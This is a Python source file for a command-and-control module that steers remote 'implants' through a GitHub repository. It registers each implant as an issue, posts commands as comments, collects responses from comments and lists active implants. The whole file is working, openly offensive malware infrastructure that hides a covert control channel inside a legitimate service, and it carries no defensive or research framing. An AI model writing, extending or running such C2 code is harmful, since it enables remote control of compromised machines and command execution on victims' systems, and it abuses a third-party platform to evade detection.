#!/usr/bin/env python3
"""
:((: GitHub C2 Module
Commands via issues, responses via comments
"""

import requests
import time
import json
import os
from datetime import datetime

class GitHubC2:
    def __init__(self, config_file="configs/settings.json"):
        """Initialize with config"""
        self.load_config(config_file)
        
    def load_config(self, config_file):
        """Load GitHub configuration"""
        try:
            with open(config_file, 'r') as f:
                config = json.load(f)
                github_config = config.get('github', {})
                
            self.token = github_config.get('token', '')
            self.repo = github_config.get('data_repo', '')
            self.owner = github_config.get('owner', '')
            
            if not all([self.token, self.repo, self.owner]):
                print(":((: [GitHub] Missing configuration. Check configs/settings.json")
                return
                
            self.base_url = f"https://api.github.com/repos/{self.owner}/{self.repo}"
            self.headers = {
                "Authorization": f"token {self.token}",
                "Accept": "application/vnd.github.v3+json"
            }
        except Exception as e:
            print(f":((: [GitHub] Failed to load config: {e}")
            
    def test_connection(self):
        """Test if GitHub token works"""
        try:
            r = requests.get(f"{self.base_url}", headers=self.headers)
            return r.status_code == 200
        except:
            return False
            
    def register_implant(self, implant_id, device_info=""):
        """Create a new issue for an implant"""
        data = {
            "title": f"Implant: {implant_id}",
            "body": json.dumps({
                "first_seen": str(datetime.now()),
                "device": device_info,
                "status": "active",
                "last_checkin": str(datetime.now())
            }, indent=2),
            "labels": ["implant", implant_id]
        }
        r = requests.post(f"{self.base_url}/issues", headers=self.headers, json=data)
        
        if r.status_code == 201:
            print(f":((: [GitHub] Implant {implant_id} registered as issue #{r.json()['number']}")
            return r.json()["number"]
        else:
            print(f":((: [GitHub] Failed to register implant: {r.status_code}")
            return None
            
    def post_command(self, implant_id, command):
        """Post a command to an implant's issue"""
        # Find the issue
        issues = requests.get(
            f"{self.base_url}/issues", 
            headers=self.headers,
            params={"labels": implant_id, "state": "open"}
        ).json()
        
        if not issues:
            print(f":((: [GitHub] No issue found for {implant_id}")
            return False
            
        issue_number = issues[0]["number"]
        
        # Post command as comment
        comment_body = f"```cmd\n{command}\n```\n\n<!-- :((: command -->"
        r = requests.post(
            f"{self.base_url}/issues/{issue_number}/comments",
            headers=self.headers,
            json={"body": comment_body}
        )
        
        if r.status_code == 201:
            print(f":((: [GitHub] Command sent to {implant_id}: {command}")
            return True
        return False
        
    def check_responses(self, implant_id):
        """Get all new responses from an implant"""
        issues = requests.get(
            f"{self.base_url}/issues",
            headers=self.headers,
            params={"labels": implant_id}
        ).json()
        
        if not issues:
            return []
            
        issue_number = issues[0]["number"]
        comments = requests.get(
            f"{self.base_url}/issues/{issue_number}/comments",
            headers=self.headers
        ).json()
        
        responses = []
        for comment in comments:
            if "```response" in comment["body"]:
                # Extract data
                data = comment["body"].split("```response")[1].split("```")[0].strip()
                responses.append({
                    "time": comment["created_at"],
                    "data": data,
                    "id": comment["id"]
                })
                
        return responses
        
    def list_implants(self, active_only=True):
        """List all registered implants"""
        params = {"labels": "implant"}
        if active_only:
            params["state"] = "open"
            
        issues = requests.get(
            f"{self.base_url}/issues",
            headers=self.headers,
            params=params
        ).json()
        
        implants = []
        for issue in issues:
            try:
                body_data = json.loads(issue["body"])
            except:
                body_data = {"status": "unknown"}
                
            implant_id = None
            for label in issue["labels"]:
                if label["name"] != "implant":
                    implant_id = label["name"]
                    break
                    
            implants.append({
                "id": implant_id,
                "status": body_data.get("status", "unknown"),
                "last_checkin": body_data.get("last_checkin", "unknown"),
                "issue_number": issue["number"],
                "url": issue["html_url"]
            })
            
        return implants

# Test if run directly
if __name__ == "__main__":
    c2 = GitHubC2()
    
    if c2.test_connection():
        print(":)) [GitHub] Connection successful")
    else:
        print(":(( [GitHub] Connection failed - check your token")